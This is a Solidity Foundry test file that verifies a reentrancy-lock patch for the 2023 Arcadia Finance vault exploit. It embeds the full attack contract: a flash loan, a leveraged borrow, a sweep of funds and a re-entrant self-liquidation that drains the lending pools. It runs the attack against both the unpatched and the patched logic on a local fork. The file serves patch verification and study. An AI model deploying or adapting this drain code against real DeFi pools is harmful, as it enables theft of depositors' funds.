// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import {IERC20, IAaveFlashloan} from "./../interface.sol";

// Patch verification for the Arcadia Finance (Jul 2023) reentrant self-liquidation.
//
// The fix (patch/fix.diff): the Vault logic gets a reentrancy lock (`nonReentrant`,
// a `locked` flag appended after the last storage variable) on vaultManagementAction(),
// liquidateVault() and upgradeVault() -- the guard Arcadia added to its Account in
// accounts-v2 commit c403ce7. While an action is running, the action handler can no
// longer get the vault liquidated: Vault.liquidateVault() reverts with "V: REENTRANCY".
//
// The patched runtime in patch/runtime/<address>.hex is the patched source compiled with
// the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched"
// mode. Every vault is an EIP-1967 proxy that delegatecalls this logic contract, so
// etching the logic patches every vault, including the ones the attack creates.
//
// Run offline: _shared/run_poc.sh 2023-07-ArcadiaFi_exp --match-path test/ArcadiaFi_patch.sol -vv

interface IArcadiaFactory {
    function createVault(uint256 salt, uint16 vaultVersion, address baseCurrency) external returns (address vault);
}

interface IArcadiaLendingPool {
    function doActionWithLeverage(
        uint256 amountBorrowed,
        address vault,
        address actionHandler,
        bytes calldata actionData,
        bytes3 referrer
    ) external;
    function liquidateVault(address vault) external;
    function borrow(uint256 amount, address vault, address to, bytes3 referrer) external;
    function repay(uint256 amount, address vault) external;
    function maxWithdraw(address owner) external view returns (uint256);
}

interface IArcadiaVault {
    function vaultManagementAction(address actionHandler, bytes calldata actionData) external returns (address, uint256);
    function deposit(address[] calldata assetAddresses, uint256[] calldata assetIds, uint256[] calldata assetAmounts)
        external;
    function openTrustedMarginAccount(address creditor) external;
    function owner() external view returns (address);
    function trustedCreditor() external view returns (address);
    function erc20Balances(address asset) external view returns (uint256);
    function getCollateralValue() external view returns (uint256);
    function getLiquidationValue() external view returns (uint256);
    function getUsedMargin() external view returns (uint256);
}

struct ActionData {
    address[] assets;
    uint256[] assetIds;
    uint256[] assetAmounts;
    uint256[] assetTypes;
    uint256[] actionBalances;
}

IERC20 constant WETH = IERC20(0x4200000000000000000000000000000000000006);
IERC20 constant USDC = IERC20(0x7F5c764cBc14f9669B88837ca1490cCa17c31607);
IAaveFlashloan constant AAVE_V3 = IAaveFlashloan(0x794a61358D6845594F94dc1DB02A252b5b4814aD);
IArcadiaFactory constant FACTORY = IArcadiaFactory(0x00CB53780Ea58503D3059FC02dDd596D0Be926cB);
IArcadiaLendingPool constant DARC_WETH = IArcadiaLendingPool(0xD417c28aF20884088F600e724441a3baB38b22cc);
IArcadiaLendingPool constant DARC_USDC = IArcadiaLendingPool(0x9aa024D3fd962701ED17F76c17CaB22d3dc9D92d);
address constant ACTION_MULTICALL = 0x2dE7BbAAaB48EAc228449584f94636bb20d63E65;
address constant VAULT_LOGIC = 0x3Ae354d7E49039CcD582f1F3c9e65034fFd17baD;

/// The DeFiHackLabs attack from test/ArcadiaFi_exp.sol (testExploit + executeOperation +
/// WETHDrain/USDCDrain), moved into its own contract so it can run against both versions.
contract ArcadiaAttacker {
    IArcadiaVault public Proxy1;
    IArcadiaVault public Proxy2;

    function run() external {
        address[] memory assets = new address[](2);
        assets[0] = address(WETH);
        assets[1] = address(USDC);
        uint256[] memory amounts = new uint256[](2);
        amounts[0] = 29_847_813_623_947_075_968;
        amounts[1] = 11_916_676_700;
        uint256[] memory modes = new uint256[](2);
        AAVE_V3.flashLoan(address(this), assets, amounts, modes, address(this), "", 0);
    }

    function executeOperation(
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata,
        address,
        bytes calldata
    ) external returns (bool) {
        WETH.approve(address(AAVE_V3), type(uint256).max);
        USDC.approve(address(AAVE_V3), type(uint256).max);
        Proxy1 = _drain(DARC_WETH, assets[0], amounts[0], 15_113, 1e18);
        Proxy2 = _drain(DARC_USDC, assets[1], amounts[1], 15_114, 50e6);
        return true;
    }

    function _drain(IArcadiaLendingPool pool, address token, uint256 amount, uint256 salt, uint256 dust)
        internal
        returns (IArcadiaVault proxy)
    {
        proxy = IArcadiaVault(FACTORY.createVault(salt, uint16(1), token)); // create vault
        proxy.openTrustedMarginAccount(address(pool)); // open margin account
        IERC20(token).approve(address(proxy), type(uint256).max);
        {
            address[] memory assetAddresses = new address[](1);
            assetAddresses[0] = token;
            uint256[] memory assetIds = new uint256[](1);
            uint256[] memory assetAmounts = new uint256[](1);
            assetAmounts[0] = amount;
            proxy.deposit(assetAddresses, assetIds, assetAmounts); // deposit collateral
        }

        ActionData memory empty = ActionData(
            new address[](0), new uint256[](0), new uint256[](0), new uint256[](0), new uint256[](0)
        );
        ActionData memory incoming = ActionData(
            new address[](1), new uint256[](1), new uint256[](1), new uint256[](1), new uint256[](1)
        );
        incoming.assets[0] = token;
        address[] memory to = new address[](1);
        to[0] = token;
        bytes[] memory data = new bytes[](1);
        data[0] = abi.encodeWithSignature("approve(address,uint256)", address(proxy), type(uint256).max);
        pool.doActionWithLeverage(
            IERC20(token).balanceOf(address(pool)) - dust,
            address(proxy),
            ACTION_MULTICALL,
            abi.encode(empty, incoming, to, data),
            bytes3(0)
        ); // leveraged lending

        SweepAndLiquidate helper = new SweepAndLiquidate(token, address(pool), address(proxy));

        ActionData memory outgoing = ActionData(
            new address[](1), new uint256[](1), new uint256[](1), new uint256[](0), new uint256[](0)
        );
        outgoing.assets[0] = token;
        outgoing.assetAmounts[0] = IERC20(token).balanceOf(address(proxy));
        address[] memory toAddress = new address[](2);
        toAddress[0] = token;
        toAddress[1] = address(helper);
        bytes[] memory datas = new bytes[](2);
        datas[0] = abi.encodeWithSignature("approve(address,uint256)", address(helper), type(uint256).max);
        datas[1] = abi.encodeWithSignature("rekt()");
        // withdraw everything to the handler, sweep it out and re-enter liquidateVault()
        proxy.vaultManagementAction(ACTION_MULTICALL, abi.encode(outgoing, empty, toAddress, datas));
    }
}

/// Helper1 / Helper2 of the PoC (identical apart from the token and pool).
contract SweepAndLiquidate {
    address owner;
    IERC20 token;
    IArcadiaLendingPool pool;
    address proxy;

    constructor(address token_, address pool_, address proxy_) {
        owner = msg.sender;
        token = IERC20(token_);
        pool = IArcadiaLendingPool(pool_);
        proxy = proxy_;
    }

    function rekt() external {
        token.transferFrom(ACTION_MULTICALL, owner, token.balanceOf(ACTION_MULTICALL)); // sweep funds out
        pool.liquidateVault(proxy); // re-enter: liquidate the now-empty vault
    }
}

contract ArcadiaFiPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x3ae354d7e49039ccd582f1f3c9e65034ffd17bad.hex";
    // The fork state already has code at this test contract's first CREATE address
    // (CreateCollision), so the attacker is deployed with CREATE2 and a fixed salt.
    bytes32 constant ATTACKER_SALT = keccak256("ArcadiaFi_patch");
    // Factory.createVault() salts the vault address with tx.origin. Under forge's default
    // sender those addresses are occupied in anvil_state.json, so the attack runs with the
    // historical attacker EOA as tx.origin -- as the EVM Playground does.
    address constant ATTACKER_EOA = 0xD3641C912a6A4c30338787E3C464420b561A9467;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8550", 106_676_494);
        vm.label(address(WETH), "WETH");
        vm.label(address(USDC), "USDC");
        vm.label(address(DARC_WETH), "darcWETH");
        vm.label(address(DARC_USDC), "darcUSDC");
        vm.label(ACTION_MULTICALL, "ActionMultiCall");
        vm.label(VAULT_LOGIC, "VaultLogic");
    }

    function _applyPatch() internal {
        vm.etch(VAULT_LOGIC, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the unpatched Vault logic lets the attack drain both lending pools.
    function test_vulnerable_selfLiquidationDrainsPools() public {
        uint256 wethPoolBefore = WETH.balanceOf(address(DARC_WETH));
        uint256 usdcPoolBefore = USDC.balanceOf(address(DARC_USDC));
        ArcadiaAttacker attacker = new ArcadiaAttacker{salt: ATTACKER_SALT}();
        vm.prank(ATTACKER_EOA, ATTACKER_EOA);
        attacker.run();

        emit log_named_decimal_uint("vulnerable: attacker WETH", WETH.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: attacker USDC", USDC.balanceOf(address(attacker)), 6);
        emit log_named_decimal_uint("vulnerable: darcWETH lost", wethPoolBefore - WETH.balanceOf(address(DARC_WETH)), 18);
        emit log_named_decimal_uint("vulnerable: darcUSDC lost", usdcPoolBefore - USDC.balanceOf(address(DARC_USDC)), 6);
        assertGt(WETH.balanceOf(address(attacker)), 148 ether, "attacker keeps ~148 WETH");
        assertGt(USDC.balanceOf(address(attacker)), 59_000e6, "attacker keeps ~59.5K USDC");
        // the debt was erased by the self-liquidation: the pool books nothing against the vault
        assertEq(DARC_WETH.maxWithdraw(address(attacker.Proxy1())), 0, "debt erased");
    }

    /// The patched Vault: the re-entrant liquidateVault() reverts and the whole attack unwinds.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 wethPoolBefore = WETH.balanceOf(address(DARC_WETH));
        uint256 usdcPoolBefore = USDC.balanceOf(address(DARC_USDC));
        ArcadiaAttacker attacker = new ArcadiaAttacker{salt: ATTACKER_SALT}();

        // Vault.liquidateVault -> "V: REENTRANCY"; ActionMultiCall re-wraps the call's revert
        // data with require(success, string(result)); the rest of the stack bubbles it up.
        bytes memory inner = abi.encodeWithSignature("Error(string)", "V: REENTRANCY");
        vm.expectRevert(abi.encodeWithSignature("Error(string)", string(inner)));
        vm.prank(ATTACKER_EOA, ATTACKER_EOA);
        attacker.run();

        emit log_named_decimal_uint("patched: attacker WETH", WETH.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: darcWETH balance", WETH.balanceOf(address(DARC_WETH)), 18);
        emit log_named_decimal_uint("patched: darcUSDC balance", USDC.balanceOf(address(DARC_USDC)), 6);
        assertEq(WETH.balanceOf(address(attacker)), 0, "no WETH stolen");
        assertEq(USDC.balanceOf(address(attacker)), 0, "no USDC stolen");
        assertEq(WETH.balanceOf(address(DARC_WETH)), wethPoolBefore, "darcWETH keeps its liquidity");
        assertEq(USDC.balanceOf(address(DARC_USDC)), usdcPoolBefore, "darcUSDC keeps its liquidity");
    }

    function _openVault(address user, uint256 salt, uint256 collateral) internal returns (IArcadiaVault vault) {
        deal(address(WETH), user, collateral);
        vm.startPrank(user);
        vault = IArcadiaVault(FACTORY.createVault(salt, uint16(1), address(WETH)));
        vault.openTrustedMarginAccount(address(DARC_WETH));
        WETH.approve(address(vault), type(uint256).max);
        address[] memory assets = new address[](1);
        assets[0] = address(WETH);
        uint256[] memory ids = new uint256[](1);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = collateral;
        vault.deposit(assets, ids, amounts);
        vm.stopPrank();
    }

    /// The lock is released after every action: leveraged actions and plain vault actions keep working.
    function test_patched_leveragedActionsStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        IArcadiaVault vault = _openVault(alice, 777, 10 ether);

        ActionData memory empty = ActionData(
            new address[](0), new uint256[](0), new uint256[](0), new uint256[](0), new uint256[](0)
        );
        ActionData memory incoming = ActionData(
            new address[](1), new uint256[](1), new uint256[](1), new uint256[](1), new uint256[](1)
        );
        incoming.assets[0] = address(WETH);
        address[] memory to = new address[](1);
        to[0] = address(WETH);
        bytes[] memory data = new bytes[](1);
        data[0] = abi.encodeWithSignature("approve(address,uint256)", address(vault), type(uint256).max);

        // 1) leveraged borrow of 5 WETH, deposited back into the vault through the action handler
        vm.prank(alice);
        DARC_WETH.doActionWithLeverage(5 ether, address(vault), ACTION_MULTICALL, abi.encode(empty, incoming, to, data), bytes3(0));
        assertEq(vault.erc20Balances(address(WETH)), 15 ether, "borrowed WETH deposited into the vault");
        assertGe(DARC_WETH.maxWithdraw(address(vault)), 5 ether, "debt booked");
        assertEq(vault.trustedCreditor(), address(DARC_WETH), "margin account still open");

        // 2) a second action, called directly by the owner: the lock was released
        vm.prank(alice);
        vault.vaultManagementAction(ACTION_MULTICALL, abi.encode(empty, incoming, to, data));
        assertEq(vault.erc20Balances(address(WETH)), 15 ether, "balance unchanged by the no-op action");

        // 3) an action that would leave the vault unhealthy is still refused by the final health check
        ActionData memory outgoing = ActionData(
            new address[](1), new uint256[](1), new uint256[](1), new uint256[](0), new uint256[](0)
        );
        outgoing.assets[0] = address(WETH);
        outgoing.assetAmounts[0] = 15 ether;
        bytes[] memory steal = new bytes[](1);
        steal[0] = abi.encodeWithSignature("transfer(address,uint256)", alice, 15 ether);
        vm.prank(alice);
        vm.expectRevert("V_VMA: Vault Unhealthy");
        vault.vaultManagementAction(ACTION_MULTICALL, abi.encode(outgoing, empty, to, steal));
    }

    /// Honest liquidations still go through LendingPool -> Liquidator -> Vault.liquidateVault():
    /// a highly leveraged WETH vault becomes liquidatable once a year of interest has accrued.
    function test_patched_liquidationStillWorks() public {
        _applyPatch();
        address bob = makeAddr("bob");
        IArcadiaVault vault = _openVault(bob, 778, 170 ether);
        // borrow 97% of the collateral value: ~97% of the pool's liquidity
        uint256 borrowed = vault.getCollateralValue() * 97 / 100;
        vm.prank(bob);
        DARC_WETH.borrow(borrowed, address(vault), bob, bytes3(0));
        emit log_named_decimal_uint("borrowed", borrowed, 18);
        assertEq(vault.trustedCreditor(), address(DARC_WETH));

        vm.warp(block.timestamp + 365 days);
        uint256 debt = DARC_WETH.maxWithdraw(address(vault));
        emit log_named_decimal_uint("debt after a year", debt, 18);
        emit log_named_decimal_uint("liquidation value", vault.getLiquidationValue(), 18);
        assertGt(debt, vault.getLiquidationValue(), "vault is underwater");

        address keeper = makeAddr("keeper");
        vm.prank(keeper);
        DARC_WETH.liquidateVault(address(vault));

        assertEq(DARC_WETH.maxWithdraw(address(vault)), 0, "debt moved to the auction");
        assertEq(vault.trustedCreditor(), address(0), "margin account closed");
        assertTrue(vault.owner() != bob, "vault handed to the liquidator for auction");
    }
}
